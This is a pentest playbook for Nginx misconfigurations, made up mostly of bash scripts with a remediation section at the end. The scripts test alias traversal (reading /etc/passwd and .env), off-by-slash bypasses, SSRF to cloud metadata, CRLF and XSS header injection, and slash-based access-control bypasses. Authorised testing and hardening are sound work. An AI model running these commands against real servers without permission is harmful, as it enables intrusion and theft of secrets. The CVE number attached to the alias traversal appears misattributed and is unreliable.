# Nginx Misconfiguration — Alias Traversal, Off-by-Slash, Proxy Misrouting, Header Injection

Common Nginx misconfigurations that expose sensitive files, enable path traversal, or allow request smuggling and header injection.

## Overview

Nginx is the most widely deployed reverse proxy and web server. Its flexible configuration syntax makes it easy to introduce subtle but critical security flaws. This playbook covers detection techniques for version disclosure, alias traversal, off-by-slash bugs, proxy_pass misrouting, header injection via `$uri`, exposed status pages, and `merge_slashes` issues.

## Prerequisites

- Kali Linux or equivalent pentest distribution
- Tools: `nmap`, `curl`, `httpx`, `nuclei`, `nikto`, `ffuf`, `gobuster`
- Network access to the target Nginx server
- Output directory prepared:

```bash
TARGET="target.com"
mkdir -p /workspace/output/TARGET_nginx_misconfig
OUTDIR="/workspace/output/TARGET_nginx_misconfig"
```

---

## Phase 1: Detect Nginx Version and Fingerprinting

```bash
# Grab server header for version disclosure
curl -s -I "https://$TARGET/" | grep -i "server:"
curl -s -I "https://$TARGET/nonexistent_page_12345" | grep -i "server:\|nginx"

# Nmap service detection on HTTP/HTTPS ports
nmap -sV -p 80,443,8080,8443 "$TARGET" -oN "$OUTDIR/nmap_nginx.txt"

# httpx probe for server technology
echo "$TARGET" | httpx -silent -server -status-code -title -o "$OUTDIR/httpx_probe.txt"

# Force error pages to leak version (414 URI Too Long)
python3 -c "print('GET /' + 'A'*65535 + ' HTTP/1.1\r\nHost: $TARGET\r\n\r\n')" | \
  nc "$TARGET" 80 2>/dev/null | head -5

# Check for custom error pages that leak nginx version
for code_path in /404_test_xyz /502_test_xyz /%00; do
  curl -s "https://$TARGET$code_path" | grep -i "nginx" | head -3
done

# Nuclei scan for known Nginx signatures
nuclei -u "https://$TARGET" -tags nginx -o "$OUTDIR/nuclei_nginx_tags.txt"
```

---

## Phase 2: Alias Traversal (CVE-2018-14574 Pattern)

Nginx `alias` directive without a trailing slash on the `location` creates a path traversal when the alias path does not end with `/`.

```bash
# Classic alias traversal: location /files { alias /data/files; }
# Accessing /files../etc/passwd resolves to /data/etc/passwd
for prefix in /static /files /assets /media /uploads /images /docs /content; do
  RESP=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET${prefix}../etc/passwd")
  if [ "$RESP" = "200" ]; then
    echo "[VULN] Alias traversal at ${prefix}../etc/passwd"
    curl -s "https://$TARGET${prefix}../etc/passwd" | head -5 | tee -a "$OUTDIR/alias_traversal.txt"
  fi
done

# Try reading Nginx config itself
for prefix in /static /files /assets /media; do
  curl -s "https://$TARGET${prefix}../etc/nginx/nginx.conf" >> "$OUTDIR/alias_nginx_conf.txt"
  curl -s "https://$TARGET${prefix}../etc/nginx/conf.d/default.conf" >> "$OUTDIR/alias_nginx_conf.txt"
done

# Attempt to read application source via alias traversal
for prefix in /static /assets; do
  for target_file in app.py settings.py manage.py .env config.js package.json; do
    RESP=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET${prefix}../$target_file")
    [ "$RESP" = "200" ] && echo "[EXPOSED] ${prefix}../$target_file" | tee -a "$OUTDIR/alias_traversal.txt"
  done
done
```

---

## Phase 3: Off-by-Slash Misconfiguration

When `location /api` (no trailing slash) proxies to `proxy_pass http://backend/`, a request to `/api../internal` gets forwarded to the backend as `/../internal`, bypassing path restrictions.

```bash
# Test off-by-slash on common proxy locations
PROXY_PATHS=("/api" "/app" "/service" "/backend" "/internal" "/admin" "/portal" "/gateway")

for path in "${PROXY_PATHS[@]}"; do
  # Without trailing slash — triggers off-by-slash
  R1=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET${path}../")
  R2=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET${path}..//etc/passwd")
  R3=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET${path}../server-status")

  echo "Path: ${path}../ → $R1 | ${path}..//etc/passwd → $R2 | ${path}../server-status → $R3" \
    | tee -a "$OUTDIR/off_by_slash.txt"
done

# Attempt to access internal services via off-by-slash
for path in "${PROXY_PATHS[@]}"; do
  # Access internal endpoints not meant to be exposed
  for internal in "/metrics" "/health" "/debug" "/actuator" "/env" "/admin"; do
    RESP=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET${path}..${internal}")
    if [ "$RESP" = "200" ]; then
      echo "[VULN] Off-by-slash: ${path}..${internal}" | tee -a "$OUTDIR/off_by_slash.txt"
    fi
  done
done
```

---

## Phase 4: proxy_pass Misrouting and SSRF

```bash
# Detect misrouted proxy_pass by sending crafted Host headers
curl -s -H "Host: 127.0.0.1" "https://$TARGET/" -o "$OUTDIR/proxy_host_127.txt"
curl -s -H "Host: localhost" "https://$TARGET/" -o "$OUTDIR/proxy_host_localhost.txt"
curl -s -H "Host: internal.service" "https://$TARGET/" -o "$OUTDIR/proxy_host_internal.txt"

# Test for SSRF through proxy_pass with @-based URL routing
curl -s "https://$TARGET/proxy?url=http://127.0.0.1:8080/" -o "$OUTDIR/ssrf_test.txt"
curl -s "https://$TARGET/fetch?target=http://169.254.169.254/latest/meta-data/" \
  -o "$OUTDIR/ssrf_metadata.txt"

# Absolute URI handling — some Nginx configs forward the full URI
curl -s -X GET "http://$TARGET" \
  -H "Host: $TARGET" \
  --request-target "http://169.254.169.254/latest/meta-data/" 2>/dev/null \
  | tee "$OUTDIR/proxy_absolute_uri.txt"

# X-Forwarded-Host / X-Original-URL abuse
curl -s "https://$TARGET/" -H "X-Forwarded-Host: evil.com" -D- | head -20
curl -s "https://$TARGET/" -H "X-Original-URL: /admin" -D- | head -20
curl -s "https://$TARGET/" -H "X-Rewrite-URL: /admin" -D- | head -20

# Backend port scan through misrouted proxy
for port in 8080 8443 3000 5000 9090 9200 6379 27017; do
  RESP=$(curl -s -o /dev/null -w "%{http_code}" -H "Host: 127.0.0.1:$port" "https://$TARGET/")
  [ "$RESP" != "000" ] && [ "$RESP" != "502" ] && \
    echo "Port $port responded: $RESP" | tee -a "$OUTDIR/proxy_port_scan.txt"
done
```

---

## Phase 5: Header Injection via $uri

When Nginx uses `$uri` or `$document_uri` in `return` or `rewrite` directives, the decoded URI is inserted directly, enabling CRLF/header injection.

```bash
# Test CRLF injection via $uri in redirect rules
# Payload: inject a Set-Cookie header
PAYLOAD="%0d%0aSet-Cookie:%20injected=true"
curl -s -D- "https://$TARGET/${PAYLOAD}" 2>/dev/null | grep -i "set-cookie: injected"

# Inject arbitrary response headers
PAYLOAD2="%0d%0aX-Injected:%20true%0d%0a"
curl -s -D- "https://$TARGET/redirect${PAYLOAD2}" | grep -i "x-injected"

# Test on common redirect endpoints
for endpoint in /login /redirect /go /url /redir /out /link; do
  RESP_HEADERS=$(curl -s -D- "https://$TARGET${endpoint}/%0d%0aX-Test:%20injected" -o /dev/null)
  if echo "$RESP_HEADERS" | grep -qi "x-test: injected"; then
    echo "[VULN] CRLF injection at $endpoint" | tee -a "$OUTDIR/crlf_injection.txt"
  fi
done

# XSS via CRLF + body injection
XSS_PAYLOAD="%0d%0a%0d%0a<script>alert(1)</script>"
curl -s "https://$TARGET/${XSS_PAYLOAD}" -o "$OUTDIR/crlf_xss_test.html"

# Nuclei CRLF check
nuclei -u "https://$TARGET" -tags crlf -o "$OUTDIR/nuclei_crlf.txt"
```

---

## Phase 6: Exposed Nginx Status Page

```bash
# Nginx stub_status exposes active connections, requests/sec, etc.
STATUS_PATHS=(
  "/nginx_status" "/stub_status" "/server_status" "/nginx-status"
  "/status" "/basic_status" "/_status" "/server-status"
)

for path in "${STATUS_PATHS[@]}"; do
  RESP=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$path")
  if [ "$RESP" = "200" ]; then
    echo "[EXPOSED] Nginx status at $path" | tee -a "$OUTDIR/status_page.txt"
    curl -s "https://$TARGET$path" | tee -a "$OUTDIR/status_page.txt"
  fi
done

# Also try on non-standard ports
for port in 8080 8443 81 8888; do
  for path in "/nginx_status" "/stub_status" "/status"; do
    RESP=$(curl -s -o /dev/null -w "%{http_code}" "http://$TARGET:$port$path" --connect-timeout 3)
    [ "$RESP" = "200" ] && echo "[EXPOSED] $port$path" | tee -a "$OUTDIR/status_page.txt"
  done
done

# Monitor status page over time to profile traffic patterns
for i in $(seq 1 10); do
  curl -s "https://$TARGET/nginx_status" >> "$OUTDIR/status_over_time.txt"
  echo "---" >> "$OUTDIR/status_over_time.txt"
  sleep 2
done
```

---

## Phase 7: merge_slashes Issue

When `merge_slashes` is set to `off` (or interacts with certain location blocks), double/triple slashes bypass path-based access controls.

```bash
# Test if merge_slashes is disabled — double slashes bypass location matching
PROTECTED_PATHS=("/admin" "/internal" "/api/admin" "/dashboard" "/config" "/manage")

for path in "${PROTECTED_PATHS[@]}"; do
  NORMAL=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$path")
  DOUBLE=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET//$( echo "$path" | sed 's|^/||')")
  TRIPLE=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET///$( echo "$path" | sed 's|^/||')")
  ENCODED=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/%2f$( echo "$path" | sed 's|^/||')")

  if [ "$NORMAL" != "$DOUBLE" ] || [ "$NORMAL" != "$TRIPLE" ]; then
    echo "[MERGE_SLASHES] $path → normal=$NORMAL double=$DOUBLE triple=$TRIPLE encoded=$ENCODED" \
      | tee -a "$OUTDIR/merge_slashes.txt"
  fi
done

# Path normalization bypass with backslash (Windows backends)
for path in "${PROTECTED_PATHS[@]}"; do
  BACKSLASH=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$( echo "$path" | sed 's|/|\\|g')")
  [ "$BACKSLASH" = "200" ] && echo "[BYPASS] Backslash: $path → $BACKSLASH" | tee -a "$OUTDIR/merge_slashes.txt"
done

# Semicolon path parameter bypass (Tomcat/Jetty behind Nginx)
for path in "${PROTECTED_PATHS[@]}"; do
  SEMI=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET${path};.css")
  DOT=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET${path}/.randomfile")
  echo "$path → semicolon=$SEMI dot-segment=$DOT" | tee -a "$OUTDIR/merge_slashes.txt"
done
```

---

## Report Template

```
## Nginx Misconfiguration Assessment — $TARGET

### Executive Summary
[High-level findings: number of critical, high, medium, low issues]

### Findings

| # | Finding                        | Severity | Evidence File                |
|---|--------------------------------|----------|-----------------------------|
| 1 | Nginx version disclosure       | Low      | nmap_nginx.txt              |
| 2 | Alias traversal to /etc/passwd | Critical | alias_traversal.txt         |
| 3 | Off-by-slash path bypass       | High     | off_by_slash.txt            |
| 4 | SSRF via proxy_pass misrouting | Critical | proxy_port_scan.txt         |
| 5 | CRLF injection via $uri        | High     | crlf_injection.txt          |
| 6 | Exposed stub_status page       | Medium   | status_page.txt             |
| 7 | merge_slashes access bypass    | High     | merge_slashes.txt           |

### Remediation
1. Add `server_tokens off;` to hide Nginx version
2. Ensure `alias` directives end with `/` and `location` blocks match with trailing slash
3. Match trailing slashes in `location` and `proxy_pass` consistently
4. Use `$request_uri` instead of `$uri` in return/rewrite to prevent CRLF injection
5. Restrict `stub_status` to localhost: `allow 127.0.0.1; deny all;`
6. Keep `merge_slashes on;` (default) unless explicitly needed
7. Sanitize `Host`, `X-Forwarded-Host`, and `X-Original-URL` headers
```

## Pro Tips

1. **Alias traversal** is one of the most common Nginx vulns — always test static file locations without trailing slashes
2. **Off-by-slash** bugs are subtle: `location /api` + `proxy_pass http://backend/` allows `/api../` to reach the backend root
3. **$uri vs $request_uri** — `$uri` is decoded and enables CRLF injection; always prefer `$request_uri`
4. **stub_status** leaks active connection counts useful for timing attacks and traffic profiling
5. **merge_slashes off** combined with regex locations creates access control bypasses
6. **Nginx + Tomcat** — semicolon path parameters (`;.css`) bypass Nginx location blocks but get processed by Tomcat
